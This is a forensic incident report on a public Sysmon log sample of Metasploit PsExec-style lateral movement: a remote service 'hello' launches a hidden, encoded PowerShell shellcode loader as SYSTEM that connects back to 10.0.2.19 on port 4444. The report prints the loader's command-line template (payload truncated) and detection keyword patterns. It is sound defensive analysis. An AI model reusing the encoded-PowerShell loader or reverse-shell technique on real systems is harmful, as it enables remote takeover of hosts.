# EVTX-002: Lateral Movement: Remote Service Execution over SMB (Metasploit PsExec-style service "hello" launching a PowerShell reverse-TCP stager)

## 1. Metadata

| Field | Value |
|---|---|
| Report ID | `EVTX-002` |
| Analyst | juniorboyd (analysis performed with AI assistance: Claude) |
| Date of analysis | 2026-12-16 |
| Sample source repo | https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES |
| Sample path in repo | `Lateral Movement/LM_sysmon_psexec_smb_meterpreter.evtx` |
| Local file path | `/home/claude/work/evtx-src/Lateral Movement/LM_sysmon_psexec_smb_meterpreter.evtx` (Linux analysis workspace) |
| SHA-256 of sample | `18ffdda9c24e593d6b1414b6e05c7f7a5dbffb8588a387c165431b61ab52d76f` (`sha256sum`) |
| Log channel(s) | `Microsoft-Windows-Sysmon/Operational` (10 records, RecordID 9804-9813) |
| Host name(s) in log | `IEWIN7` (IP `10.0.2.18`) |
| Event time range (UTC) | `2019-04-30 20:26:51.599` (earliest Sysmon `UtcTime`) to `2019-04-30 20:26:54.152` (last record `TimeCreated`) |
| MITRE ATT&CK tactic | Lateral Movement (TA0008); also Execution (TA0002), Command and Control (TA0011) |
| MITRE ATT&CK technique | T1021.002 Remote Services: SMB/Windows Admin Shares; T1569.002 System Services: Service Execution; T1059.001 PowerShell; T1027 Obfuscated Files or Information; T1071/T1571 (reverse TCP to port 4444) |
| Severity (your assessment) | **Critical** - remote code execution as `NT AUTHORITY\SYSTEM` from another host, with an outbound reverse shell to that host. |
| Status | Complete |

## 2. Executive Summary

On 2019-04-30 at 20:26 UTC, host `IEWIN7` (10.0.2.18) received an SMB (file-sharing) connection from `10.0.2.19`, and within about one second a new Windows service named `hello` was configured whose "program" was a hidden, encoded PowerShell command. Windows ran it with the highest local privilege (SYSTEM). The PowerShell code is a well-known in-memory loader that connected back to `10.0.2.19` on TCP port 4444, giving the remote machine a remote-control session, and the service was then disabled to reduce traces. This is the classic pattern of the Metasploit "psexec" lateral-movement module. The host should be treated as fully compromised, and `10.0.2.19` treated as an attacker-controlled machine; the credentials used to authenticate over SMB (not visible in this log) must be identified and reset.

## 3. Scope & Tools

**In scope:** the single EVTX file listed above. No live host, no memory image, no network capture, no Security or System log.

| Tool | Version | Purpose |
|---|---|---|
| Hayabusa | 4.5.2 ("December Release"), built from source (git commit `d89b3ad`) on Linux with cargo/rustc 1.97 | Sigma-based detection and timeline generation |
| Hayabusa rules | hayabusa-rules git commit `f7f5fa9` (2026-12-15), cloned 2026-12-16 | Detection rules |
| python-evtx (Python) | installed package | Parsing every record of the EVTX to raw XML for manual verification |
| Python (`base64`, `gzip`) | - | Static decoding of the embedded PowerShell payload (decoded as text/bytes only, never executed) |
| Python `csv` module | - | Reviewing the Hayabusa CSV (Timeline Explorer was **not** used) |
| `sha256sum` | coreutils | Hashing the sample |

**Hayabusa command used:**

```bash
./hayabusa dfir-timeline -f "/home/claude/work/evtx-src/Lateral Movement/LM_sysmon_psexec_smb_meterpreter.evtx" -o out/EVTX-002.csv -w -p verbose -U -C -s -K -H out/EVTX-002.html
```

**Limitations:**
- Only Sysmon is available. There is no Security 4624 (so the account and logon type used over SMB are unknown), no Security 4697 / System 7045 (service install), and no Sysmon 11 (so it cannot be confirmed whether a file was copied to `ADMIN$`).
- The decoded shellcode was only inspected statically (searching for the socket address structure); it was not disassembled in full or executed.
- One field is malformed in the raw log: Sysmon 10 (Rec 9810) `SourceImage` reads `50\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` (a leading `50` instead of `C:`). The ProcessGuid/PID match the PowerShell process PID 3872, so the event was still correlated.
- Windows Event Viewer was not used; verification was done on raw XML from python-evtx.
- Hayabusa build note (same as EVTX-001): a local one-line compatibility patch in the E01-image dependency `ys-e01-parser` and `--ignore-rust-version`; rules and detection logic were not modified.

## 4. Hayabusa Findings Summary

Total detections: **36** (high 11, medium 13, low 6, informational 6) on 8 of the 10 records (RecordID 9805 and 9812, the `Start` value changes, had no hit).

| Level | Rule Title | Count | RecordID(s) |
|---|---|---|---|
| high | Base64 Encoded PowerShell Command Detected | 3 | 9807, 9808, 9809 |
| high | Suspicious SYSTEM User Process Creation | 3 | 9807, 9808, 9809 |
| high | Potential PowerShell Command Line Obfuscation | 2 | 9808, 9809 |
| high | PowerShell as a Service in Registry | 1 | 9806 |
| high | Potential CobaltStrike Service Installations - Registry | 1 | 9806 |
| high | Abused Debug Privilege by Arbitrary Parent Processes | 1 | 9807 |
| med | Gzip Archive Decode Via PowerShell | 3 | 9807, 9808, 9809 |
| med | Suspicious FromBase64String Usage On Gzip Archive - Process Creation | 3 | 9807, 9808, 9809 |
| med | Suspicious PowerShell Invocations - Specific - ProcessCreation | 3 | 9807, 9808, 9809 |
| med | Elevated System Shell Spawned | 3 | 9807, 9808, 9809 |
| med | Cmd Launched with Hidden Start Flags to Suspicious Targets | 1 | 9807 |
| low | Non Interactive PowerShell Process Spawned | 2 | 9808, 9809 |
| low | Unusually Long PowerShell CommandLine | 2 | 9808, 9809 |
| low | Potential Executable Run Itself As Sacrificial Process | 1 | 9809 |
| low | Proc Access | 1 | 9810 |
| info | Proc Exec | 3 | 9807, 9808, 9809 |
| info | Net Conn | 2 | 9811, 9813 |
| info | Pipe Conn | 1 | 9804 |

Notes on noisy / irrelevant alerts:
- Many alerts are the same payload counted three times (cmd.exe -> powershell.exe -> powershell.exe all carry the encoded command), so 36 detections describe one action.
- "Potential CobaltStrike Service Installations - Registry" is a pattern match on a service ImagePath with `%COMSPEC%` / `start /b` / `powershell -nop -w hidden`. It is not attribution: the file name, the `hello` service, the `$s.FileName=$b` loader and port 4444 point to Metasploit, not Cobalt Strike.
- No detection was raised for the most useful network event: the inbound SMB on port 445 (Rec 9811) and the outbound connection to port 4444 (Rec 9813) only appear as informational "Net Conn". The connection to 4444 is the strongest proof of C2.

## 5. Timeline of Events

All timestamps in **UTC** (Sysmon `UtcTime` field; sorted by `UtcTime`, which differs from RecordID order for the network events because Sysmon writes network events with a delay).

| # | Timestamp (UTC) | Event ID | Host | Description |
|---|---|---|---|---|
| 1 | 2019-04-30 20:26:51.599 | Sysmon 3 (Rec 9811) | IEWIN7 | Inbound TCP to `System` (PID 4) on `10.0.2.18:445` (SMB) from `10.0.2.19:33801` (`Initiated: False`) |
| 2 | 2019-04-30 20:26:51.793 | Sysmon 18 (Rec 9804) | IEWIN7 | Named pipe `\ntsvcs` connected (Image `System`): consistent with remote Service Control Manager access over SMB |
| 3 | 2019-04-30 20:26:51.934 | Sysmon 13 (Rec 9805) | IEWIN7 | `services.exe` sets `HKLM\System\CurrentControlSet\services\hello\Start` = `DWORD (0x00000003)` (manual start) |
| 4 | 2019-04-30 20:26:51.934 | Sysmon 13 (Rec 9806) | IEWIN7 | `services.exe` sets `...\services\hello\ImagePath` = `%%COMSPEC%% /b /c start /b /min powershell.exe -nop -w hidden -noni -c "..."` with a Base64 + Gzip payload |
| 5 | 2019-04-30 20:26:51.949 | Sysmon 1 (Rec 9807) | IEWIN7 | `services.exe` (PID 460) starts `C:\Windows\system32\cmd.exe /b /c start /b /min powershell.exe -nop -w hidden -noni -c ...` (PID 3348) as `NT AUTHORITY\SYSTEM` |
| 6 | 2019-04-30 20:26:51.965 | Sysmon 1 (Rec 9808) | IEWIN7 | `cmd.exe` (PID 3348) starts `powershell.exe  -nop -w hidden -noni -c ...` (PID 3872) as SYSTEM |
| 7 | 2019-04-30 20:26:52.356 | Sysmon 1 (Rec 9809) | IEWIN7 | `powershell.exe` (PID 3872) starts `"powershell.exe" -noni -nop -w hidden -c &([scriptblock]::create(...FromBase64String(...)...))` (PID 2484) as SYSTEM |
| 8 | 2019-04-30 20:26:52.356 | Sysmon 10 (Rec 9810) | IEWIN7 | PowerShell PID 3872 opens its child PowerShell PID 2484 with `GrantedAccess 0x001fffff` (process start by the loader) |
| 9 | 2019-04-30 20:26:52.794 | Sysmon 3 (Rec 9813) | IEWIN7 | PowerShell PID 2484 (SYSTEM) connects out from `10.0.2.18:49160` to `10.0.2.19:4444` (`Initiated: True`) |
| 10 | 2019-04-30 20:26:53.168 | Sysmon 13 (Rec 9812) | IEWIN7 | `services.exe` sets `...\services\hello\Start` = `DWORD (0x00000004)` (disabled): service cleanup after execution |

From first SMB packet to reverse connection: about 1.2 seconds.

## 6. Key Evidence

| Field | Value | Source (Event ID / RecordID) |
|---|---|---|
| Process (Image) | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` (PID 2484, final stage; PIDs 3348 cmd.exe and 3872 powershell.exe before it) | Sysmon 1 / 9807, 9808, 9809 |
| Command line | `"powershell.exe" -noni -nop -w hidden -c &([scriptblock]::create((New-Object IO.StreamReader(New-Object IO.Compression.GzipStream((New-Object IO.MemoryStream(,[Convert]::FromBase64String('H4sIAIuvyFwCA7VW...'))),[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()))` (truncated here) | Sysmon 1 / 9809 |
| Parent process | Chain: `C:\Windows\System32\services.exe` (PID 460) -> `cmd.exe` (PID 3348) -> `powershell.exe` (PID 3872) -> `powershell.exe` (PID 2484) | Sysmon 1 / 9807-9809 |
| Parent command line | `C:\Windows\system32\services.exe` (for cmd.exe) | Sysmon 1 / 9807 |
| User / Account | `NT AUTHORITY\SYSTEM`, LogonId `0x3e7`, IntegrityLevel System. The remote account that authenticated over SMB is N/A (not in this log) | Sysmon 1 / 9807-9809 |
| Logon type | N/A (not in this log; would be Security 4624 type 3) | - |
| Source IP / workstation | `10.0.2.19` (source port 33801) -> `10.0.2.18:445` | Sysmon 3 / 9811 |
| Destination IP / port | `10.0.2.19:4444` from `10.0.2.18:49160`, process PowerShell PID 2484 | Sysmon 3 / 9813 |
| Target process / object | Service registry key `HKLM\System\CurrentControlSet\services\hello` (`ImagePath`, `Start` 3 then 4); named pipe `\ntsvcs` | Sysmon 13 / 9805, 9806, 9812; Sysmon 18 / 9804 |
| Other | Decoded payload (static): PowerShell that resolves `VirtualAlloc` / `CreateThread` / `WaitForSingleObject` via reflection, allocates memory with `0x3000, 0x40` (RWX), copies a 362-byte shellcode and runs it in a new thread. The shellcode bytes contain the sockaddr `02 00 11 5c 0a 00 02 13` = AF_INET, port 4444, IP 10.0.2.19, matching the observed connection. cmd.exe SHA256 `17F746D82695FA9B35493B41859D39D786D32B23A9D2E00F4011DEC7A02402AE`; powershell.exe SHA256 `6C05E11399B7E3C8ED31BAE72014CF249C144A8F4A2C54A758EB2E6FAD47AEC7` | Decoded from Rec 9806/9809; Sysmon 1 hashes |

## 7. Analysis: Why Is This Malicious (or Benign)?

- **What normal looks like:** legitimate services point `ImagePath` to an executable file on disk (e.g. `C:\Program Files\Vendor\svc.exe`). Admin tools like Sysinternals PsExec install a service named `PSEXESVC` that runs `PSEXESVC.exe`. Services do not normally run `cmd.exe /c start /b /min powershell -nop -w hidden` with a Base64 blob.
- **What is different here:**
  - The service `hello` has an `ImagePath` that is a hidden, non-interactive PowerShell one-liner with a Base64 + Gzip encoded script (Rec 9806); it ran as SYSTEM under `services.exe` (Rec 9807).
  - The service was created and run within ~0.3 s of an inbound SMB connection from `10.0.2.19` (Rec 9811) and a connection to the `\ntsvcs` pipe (Rec 9804), i.e. it was created remotely.
  - The decoded script is an in-memory shellcode runner (RWX allocation + `CreateThread`), a structure typical of Metasploit's PowerShell payloads.
  - The final PowerShell process immediately connected back to the same host `10.0.2.19` on TCP 4444 (Rec 9813), Metasploit's default listener port, and the address/port are also hard-coded in the shellcode.
  - The service was set to Disabled (`Start` = 4) about 1.2 s later (Rec 9812): cleanup, not normal service behaviour.
- **Attacker goal:** run code as SYSTEM on `IEWIN7` from `10.0.2.19` using stolen or known administrator credentials over SMB (lateral movement), and obtain an interactive remote session (Meterpreter per the sample name) for further actions.
- **Benign explanations considered:** Sysinternals PsExec or a software-deployment tool (SCCM, PDQ) would show their own service names and real executables, not an encoded PowerShell loader that opens a reverse TCP connection. Ruled out.
- **Verdict:** True Positive.
- **Confidence:** High, because three independent evidence types (SMB inbound + service registry, process chain with encoded loader, outbound connection to the same IP that is embedded in the decoded shellcode) agree.

## 8. Verification Steps Performed

Windows Event Viewer was **not** used (analysis was done on Linux). Equivalent checks were done on the raw event XML produced by python-evtx.

| # | Step | Result |
|---|---|---|
| 1 | Parsed every record of the EVTX with python-evtx, printing System fields and all EventData fields | 10 records, RecordID 9804-9813, all `Microsoft-Windows-Sysmon/Operational`, Computer `IEWIN7` |
| 2 | Counted Event IDs | EID 1 x3, EID 13 x3, EID 3 x2, EID 10 x1, EID 18 x1 |
| 3 | Matched Hayabusa `RecordID` values with `EventRecordID` in the raw XML (e.g. 9806 PowerShell-as-a-service, 9807-9809 process creation, 9813 Net Conn) | Matched; field values agree |
| 4 | Confirmed key fields in raw XML: `TargetObject`/`Details` (service key), `ParentImage`, `CommandLine`, `User`, `SourceIp`/`DestinationIp`/`DestinationPort` | Present, values as in sections 5 and 6 |
| 5 | Extracted the Base64 string from the command line and decoded it with Python `base64` + `gzip` (no execution); then decoded the inner Base64 shellcode and located the sockaddr bytes | Inner script = shellcode runner; shellcode contains 10.0.2.19 / port 4444 |
| 6 | Time check: Hayabusa was run with `-U` (UTC); compared with `UtcTime` in raw XML. Noted that the two Sysmon 3 records have `TimeCreated` ~1.4-1.5 s later than their `UtcTime` | Timeline built on `UtcTime` |

Screenshots: none (command-line analysis only).

## 9. Detection Opportunities

| Log source | Event ID | Field(s) to watch | Alert logic (plain words) |
|---|---|---|---|
| Sysmon | 13 | `TargetObject`, `Details` | Writes to `HKLM\System\CurrentControlSet\Services\*\ImagePath` containing `powershell`, `%COMSPEC%`, `cmd /c`, `-enc`, `FromBase64String` or `-w hidden` |
| System / Security | 7045 / 4697 | `ServiceFileName` / `ImagePath` | New service whose file name is a command line instead of an executable path (same keywords) |
| Sysmon | 1 | `ParentImage`, `Image`, `CommandLine` | `services.exe` -> `cmd.exe`/`powershell.exe` with `-nop -w hidden` or Base64/Gzip content |
| Sysmon | 3 | `Image`, `DestinationPort`, `DestinationIp` | `powershell.exe` making outbound connections, especially to internal hosts or to uncommon ports (4444) |
| Security | 4624 | `LogonType`, `IpAddress` | Type 3 logon with an admin account from a workstation, followed within seconds by a new service on the same host |

**Optional, detection idea in Sigma style (plain words, not a tested rule):**

```text
title:     Service ImagePath set to encoded PowerShell
log source: Windows Sysmon, registry_set
select:    EventID = 13 AND TargetObject contains "\CurrentControlSet\services\" AND TargetObject ends with "\ImagePath" AND Details contains "powershell" AND (Details contains "FromBase64String" OR Details contains "-w hidden" OR Details contains "-enc")
filter:    none expected
condition: select
level:     high
false positives: rare; some poorly written management scripts
```

## 10. Recommended Response

1. **Contain:** isolate `IEWIN7` (10.0.2.18) and `10.0.2.19`; block TCP 4444 and SMB from `10.0.2.19` at internal firewalls.
2. **Scope:** pull Security logs from `IEWIN7` around 2019-04-30 20:26 UTC to find the 4624 type 3 logon from `10.0.2.19` and the account used; search all hosts for services with PowerShell in `ImagePath`, connections to `10.0.2.19:4444`, and other SMB/service activity from `10.0.2.19`.
3. **Eradicate:** delete the `hello` service key; terminate PowerShell PID 2484 (if live); investigate `10.0.2.19` as the attacker foothold.
4. **Recover:** reset the password of the account used for the SMB logon and of any account that had a session on `IEWIN7` (SYSTEM-level code could dump credentials); consider rebuilding the host.
5. **Escalate / notify:** escalate to IR immediately as a confirmed lateral-movement incident with active C2.

## 11. Lessons Learned

- **Technical:** Metasploit's psexec module leaves a recognisable Sysmon pattern even without the System log: SMB inbound -> `\ntsvcs` pipe -> service `ImagePath` with encoded PowerShell -> `services.exe` -> `cmd.exe` -> `powershell.exe` -> outbound connection -> service disabled. The encoded payload can be decoded statically to recover the C2 address.
- **Tooling:** Hayabusa flagged the service and PowerShell clearly (many high alerts), but the same event triggers many overlapping rules and the decisive network event was only informational. One rule title (CobaltStrike) is a pattern label, not attribution.
- **Visibility gaps:** Security 4624/4697 and System 7045 would show the account and the service installation directly; PowerShell Script Block Logging (4104) would show the decoded script without manual decoding.
- **Next time I would:** collect Security and System logs alongside Sysmon, and correlate by time with the source host `10.0.2.19`.

## References

- MITRE ATT&CK: https://attack.mitre.org/techniques/T1021/002/
- MITRE ATT&CK: https://attack.mitre.org/techniques/T1569/002/ , https://attack.mitre.org/techniques/T1059/001/
- Sample repo: https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES
- Hayabusa: https://github.com/Yamato-Security/hayabusa
- Hayabusa rules: https://github.com/Yamato-Security/hayabusa-rules
